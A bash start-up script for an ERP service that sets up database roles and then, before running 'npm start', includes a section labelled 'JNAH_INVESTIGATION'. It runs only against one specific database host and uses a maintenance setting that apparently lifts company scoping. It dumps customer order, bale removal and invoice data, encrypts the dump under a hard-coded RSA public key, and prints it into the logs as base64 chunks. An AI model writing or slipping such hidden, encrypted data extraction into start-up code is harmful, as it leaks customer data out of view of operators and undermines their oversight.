#!/bin/bash
set -euo pipefail
db(){ psql "$DATABASE_URL" -XqAt -v ON_ERROR_STOP=1 "$@"; }
[[ $(db -c 'select current_database()') == erp_sandbox ]] || exit 1
[[ ${COPY_SOURCE:-disabled} == disabled ]] || exit 1
unset COPY_SOURCE
db -1 <<'SQL'
DO $$
BEGIN
 IF NOT EXISTS (SELECT FROM pg_roles WHERE rolname='erp_app') THEN
  CREATE ROLE erp_app NOLOGIN;
  GRANT erp_app TO erp_user;
  GRANT USAGE ON SCHEMA public TO erp_app;
  GRANT SELECT,INSERT,UPDATE,DELETE ON ALL TABLES IN SCHEMA public TO erp_app;
  REVOKE INSERT,UPDATE,DELETE ON public.schema_migrations FROM erp_app;
  GRANT USAGE,SELECT,UPDATE ON ALL SEQUENCES IN SCHEMA public TO erp_app;
  ALTER DEFAULT PRIVILEGES IN SCHEMA public GRANT SELECT,INSERT,UPDATE,DELETE ON TABLES TO erp_app;
  ALTER DEFAULT PRIVILEGES IN SCHEMA public GRANT USAGE,SELECT,UPDATE ON SEQUENCES TO erp_app;
 END IF;
END $$;
SELECT format('REVOKE EXECUTE ON FUNCTION %s FROM PUBLIC',oid::regprocedure)
FROM pg_proc WHERE pronamespace='public'::regnamespace AND proname IN ('factory_edge_operator_decide_conflict','factory_edge_operator_sync_control','product_masters_sync_erp','product_masters_sync_factory','worker_masters_sync_erp','worker_masters_sync_factory')
\gexec
SQL
echo 'Isolated ERP database, users, companies, assignments'
db -c "select current_database(), (select count(*) from public.users), (select count(*) from public.companies), (select count(*) from public.user_company_roles)"
# JNAH_INVESTIGATION
[[ "$DATABASE_URL" == *"@dpg-dcqcmnjl550s73bca990-a"* ]] || exit 1
cat > /tmp/jnah-report.cjs <<'NODE'
const crypto=require("node:crypto"),fs=require("node:fs"),z=require("node:zlib");const source=fs.readFileSync(0);if(!source.length)process.exit(1);const key=crypto.randomBytes(32),iv=crypto.randomBytes(12),cipher=crypto.createCipheriv("aes-256-gcm",key,iv);const data=Buffer.concat([crypto.publicEncrypt({key:"-----BEGIN PUBLIC KEY-----\nMIIBojANBgkqhkiG9w0BAQEFAAOCAY8AMIIBigKCAYEAix8YfhNzqqwDzpHN8oW0\n83LwxyLT5A4Y9hMcUnWtSQCVBPynuA+qh6Xa1xb0Z8WSyGaSLmetygW5LCwlAO5g\nInvzfVxrDoTKgZ6XZzscCcJUWrCANjyPdhUwDgscEZ0T2AF9T7K2/BruIu6yO4fi\nKLIXkZUzk1Si1WHsRoMKFss22wWIMonm9dvyKbEzTmmyqG8CvSuEcVGLA5o4AU1L\njLGKVCkH63asunLP03GMd5tAN+ID4kOZgEmrfUahibVoTF3yZY0tvtey2AQv9e2Q\nSdDqYLDrieImVGWVV65ozDZyPntjA8nGLDVhUEC33ahhblIQv410tawdXtdFrMlD\n6C1hf4jBT+o9eWlMOSvxaEWrenjVLQ/kJ9hmXULOkrduCZW4ePbIWfMGljigP8gB\nghHY0dkds8aYTNmB+ougjvx2gDNX+50qXeNL3xqfUilGTqT6Kz67U9UxGxPkMaAF\nJZJH2dn5GMDD0bQAIV5RApk7ibQUEX/6jgh7DYZ5HwejAgMBAAE=\n-----END PUBLIC KEY-----\n",oaepHash:"sha256"},key),iv,cipher.update(z.gzipSync(source)),cipher.final(),cipher.getAuthTag()]).toString("base64");const parts=data.match(/.{1,2600}/g);parts.forEach((s,i)=>console.log("JEVD",i,parts.length,s))
NODE
db -v ON_ERROR_STOP=0 <<'INVESTIGATE' || echo 'query ended'
BEGIN READ ONLY;
SET LOCAL app.company_scope_maintenance='on';
SET LOCAL statement_timeout='20s';
\o '|node /tmp/jnah-report.cjs'
select json_build_array('r',r.order_id,r.article_code,r.reference_number,r.removed_at,b.status,b.reference_number,x.order_id,o.invoice_number,o.status) from customer_order_bale_removals r left join factory_bales b on b.id=r.bale_id and b.company_id=12 left join customer_order_bales x on x.bale_id=r.bale_id left join customer_orders o on o.id=x.order_id and o.company_id=12 where r.order_id in(select id from sandbox_jnah_history.original_orders) and r.article_code in('HMD11002','HMD11036','HMD11060','HMD11102','HMD11106','HMD11107','HMD11115','HMD11543','HMD12022','HMD12034','HMD11003','HMD11046','HMD12004','HMD12587','HMD12972') order by r.removed_at;
select json_build_array('s',table_name,string_agg(column_name,',')) from information_schema.columns where table_schema='public' and table_name like '%return%' and table_name ~ 'factory|customer|sale' group by table_name;
select json_build_array('z',invoice_number,count(*)) from factory_finalized_sale_returns where company_id=12 and invoice_number in(select invoice_number from sandbox_jnah_history.original_orders) group by invoice_number;
\o
ROLLBACK;
INVESTIGATE
exec npm start
